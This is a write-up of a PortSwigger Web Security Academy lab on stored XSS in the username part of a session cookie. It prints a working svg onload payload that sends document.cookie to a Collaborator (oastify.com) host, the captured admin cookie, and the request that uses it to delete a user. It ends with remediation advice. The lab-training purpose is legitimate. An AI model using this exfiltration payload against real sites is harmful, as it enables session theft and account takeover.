# **Scanning Non-Standard Data Structures**

**Platform:** PortSwigger Web Security Academy<br>
**Category:** Authentication / Session Management / Input Validation<br>
**Difficulty:** Practitioner<br>
**Date Solved:** 2026-11-30<br>
**Severity:** Critical

### **Summary**

A stored cross-site scripting (XSS) vulnerability exists in the session cookie's username component on the `/my-account` page. The application uses a non-standard `username:token` structure inside the session cookie, and the username portion is reflected into the HTML response without sanitization. An attacker can inject arbitrary JavaScript into the username field, which is stored server-side and executed when any user (including an administrator) views the account page. This was leveraged to steal the admin's session cookie and delete a user account.

### **Affected Component**

- **Endpoint:** `GET /my-account?id=wiener`
- **Parameter:** `session` cookie — specifically the username portion before the `:` delimiter
- **Cookie structure:** `<username>%3a<token>` (e.g. `wiener%3aKm7MzA9OonLWOLYVVkN8gmvadQJCPqya`)

### **Steps to Reproduce**

1. Log in with credentials `wiener:peter`
2. Observe the session cookie: `session=wiener%3a<token>` — the `%3a` decodes to `:`, revealing a `username:token` structure
3. In Proxy history, select the `GET /my-account?id=wiener` request
4. In the request pane, highlight only the `wiener` text inside the Cookie header (before `%3a`)
5. Right-click → **"Scan selected insertion point"** → start the scan
6. After approximately one minute, Burp Scanner reports **Cross-site scripting (stored)** with High severity and Certain confidence
7. Replace the username portion of the cookie with an exfiltration payload:Preserving the token after the colon: `<payload>%3a<original-token>`
    
    ```json
    '"><svg/onload=fetch(`//COLLABORATOR-PAYLOAD/${encodeURIComponent(document.cookie)}`)>
    ```
    
9. Send the request — the payload is stored server-side
10. When the admin visits the page, their cookie is exfiltrated to Collaborator:
    
    ```livescript
    session=administrator%3aKm7MzA9OonLWOLYVVkN8gmvadQJCPqya
    ```
    
11. Use the admin's cookie to access `/admin` and delete carlos via `/admin/delete?username=carlos`

### **Proof of Concept**

**Malicious request:**
```jsx
GET /my-account?id=wiener HTTP/2Host: 0a7900eb039c391580202668002f00e1.web-security-academy.netCookie: session='"><svg/onload=fetch(`//krf15pnmii3dij1covlj30sw4naey3.oastify.com/${encodeURIComponent(document.cookie)}`)>%3a8PUp4kDxaB8tOyz4AF9cOO79xsGErSO2
```

<img width="1535" height="862" alt="image" src="https://github.com/user-attachments/assets/baa5fb86-bdfa-43d7-89f6-fb37bc68a284" />

**Collaborator interaction received (admin's cookie):**
```nix
GET /session=administrator%3aKm7MzA9OonLWOLYVVkN8gmvadQJCPqya;secret=ZItnDYESJ2gcsbpHAro5ei3iTZRXkIvt HTTP/1.1Host: krf15pnmii3dij1covlj30sw4naey3.oastify.comUser-Agent: Mozilla/5.0 (Victim)Origin: https://0a7900eb039c391580202668002f00e1.web-security-academy.net
```

**Admin account deletion:**
```makefile
GET /admin/delete?username=carlos HTTP/2Host: 0a7900eb039c391580202668002f00e1.web-security-academy.netCookie: session=administrator%3aKm7MzA9OonLWOLYVVkN8gmvadQJCPqya
```
Response: `200 OK` — lab solved.

### **Root Cause**

Two compounding issues:

1. **Non-standard data structure in cookie:** The session cookie packs `username:token` into a single value. The server parses the username from the cookie and reflects it into the page without output encoding.
2. **No input sanitization or output encoding:** The username extracted from the cookie is rendered directly into HTML (`Your username is: <value>`) without escaping special characters, enabling script injection.

### **Impact**

#### **Technical**

- Stored XSS execution in any user's browser who views the affected page
- Full session cookie theft (cookie lacks `HttpOnly` flag)
- Administrative account takeover via stolen session
- Arbitrary user deletion via admin panel access

#### **Business / Real-World**

- Complete account takeover of any user, including administrators
- An attacker could escalate from a low-privilege account to full administrative access
- User data manipulation and deletion, leading to service disruption
- Reputational damage and potential regulatory consequences if user data is compromised

### **Scope**

- The vulnerability is accessible to any authenticated user
- Impact extends to all users who visit the `/my-account` page, including administrators
- The admin panel (`/admin`) becomes reachable once the admin session is stolen

### **Remediation**

1. **Output-encode all reflected values** — HTML-encode the username when rendering it into the page (e.g. `&lt;` for `<`, `&quot;` for `"`)
2. **Set the `HttpOnly` flag** on the session cookie to prevent JavaScript access via `document.cookie`
3. **Avoid embedding user-controlled data in cookies** — use a server-side session store and reference it by an opaque, random token only
4. **Implement Content Security Policy (CSP)** to mitigate the impact of any XSS that bypasses output encoding

### **Lessons Learned & Patterns**

- **Non-standard data structures hide vulnerabilities from automated scanners.** Burp Scanner tested the full cookie as one value and found nothing. Only when the `wiener` portion was isolated with "Scan selected insertion point" did the stored XSS surface.
- **"Scan selected insertion point" is essential for manual-assisted scanning.** When parameters contain structured data (delimited values, embedded JSON, nested encoding), manually selecting the sub-component you want tested is the only way to get Scanner to test inside it.
- **Cookie structure reveals application internals.** Comparing the pre-auth cookie (`:token`) with the post-auth cookie (`wiener:token`) confirmed the server reads identity from the cookie itself — a design decision that directly enabled this attack.

### **References**

- [PortSwigger Lab: Scanning non-standard data structures](https://portswigger.net/web-security/essential-skills/using-burp-scanner-during-manual-testing/lab-scanning-non-standard-data-structures)
- [CWE-79: Improper Neutralization of Input During Web Page Generation (XSS)](https://cwe.mitre.org/data/definitions/79.html)
- [OWASP WSTG-INPV-001: Reflected Cross-Site Scripting](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Tests/07-Input_Validation_Testing/01-Testing_for_Reflected_Cross_Site_Scripting)

**Tags:** #PortSwigger #XSS #StoredXSS #NonStandardDataStructures #SessionCookie #CookieExfiltration
